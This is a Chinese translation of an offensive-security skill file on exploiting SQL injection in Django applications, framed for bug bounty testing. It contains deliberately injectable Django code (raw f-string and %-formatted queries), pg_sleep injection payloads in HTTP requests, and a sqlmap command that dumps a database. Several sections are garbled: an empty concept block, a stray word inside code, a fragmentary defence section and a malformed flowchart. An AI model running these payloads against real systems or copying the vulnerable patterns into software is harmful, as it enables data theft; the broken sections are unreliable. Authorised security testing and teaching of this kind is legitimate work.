---
name: django-sql-injection
title: Django SQL 注入
description: 识别并利用 Django 应用中的 SQL 注入漏洞，重点聚焦涉及原始查询集（`RawSQL`）、`.extra()` 使用不当，以及 Django 常规 ORM 防护被绕过的、净化不完善的过滤器的边缘情形。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [sql-injection, django, python, web-security, databases, bug-hunting]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/django-sql-injection/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Django SQL 注入

## 使用场景
- 当审计或渗透测试一个基于 Django 框架构建的 Web 应用时（通常可通过特定的会话 Cookie、管理面板或错误页面识别）。
- 用于利用开发者偏离了安全的、内置的 ORM 特性，而选择原始 SQL 执行或复杂且不安全的查询注解的那些区域。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：理解 Django ORM 的局限

```text
# 概念： ```

### 阶段 2：识别汇聚点（代码审计 / 黑盒）

```python
# 汇聚点 1：`.extra()` 方法 存在漏洞 tastefully order_by = request.GET.get('order_by')
users = User.objects.extra(order_by=[order_by])

# 汇聚点 2：RawSQL 存在漏洞 from django.db.models.expressions import RawSQL
search = request.GET.get('search')
products = Product.objects.annotate(val=RawSQL(f"select count(*) from app_product where name = '{search}'", []))

# 汇聚点 3：from django.db import connection
def custom_query(request):
    user_input = request.GET.get('username')
    with connection.cursor() as cursor:
        cursor.execute("SELECT * FROM users WHERE username = '%s'" % user_input) # 存在漏洞 ```

### 阶段 3：利用

```http
# GET /products?order_by=-id%3B%20SELECT%20pg_sleep(10)-- HTTP/1.1
Host: django-app.local

# GET /search?search=' OR 1=1; SELECT pg_sleep(5);-- HTTP/1.1
```

### 阶段 4：数据外传（基于时间）

```bash
# sqlmap -u "http://target.com/products?order_by=id" -p order_by --technique=T --dbms=postgresql --dump
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Analyze Request ] --> B{ORMs Bypsassed ]}
    B -->|Yes| C[Test Error ]
    B -->|No| D[Test Raw ]
    C --> E[Exploit ]
```


## 🔵 蓝队检测与防御
- **严格使用 ORM**：**输入验证**：关键概念
| 概念 | 描述 |
|---------|-------------|
| `.extra()` | |


## 输出格式
```
Django SQL 注入 — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Django 文档：[Security in Django - SQL Injection](https://docs.djangoproject.com/en/stable/topics/security/#sql-injection-protection)
- PortSwigger：[SQL Injection](https://portswigger.net/web-security/sql-injection)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/web-vulnerabilities/django-sql-injection/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
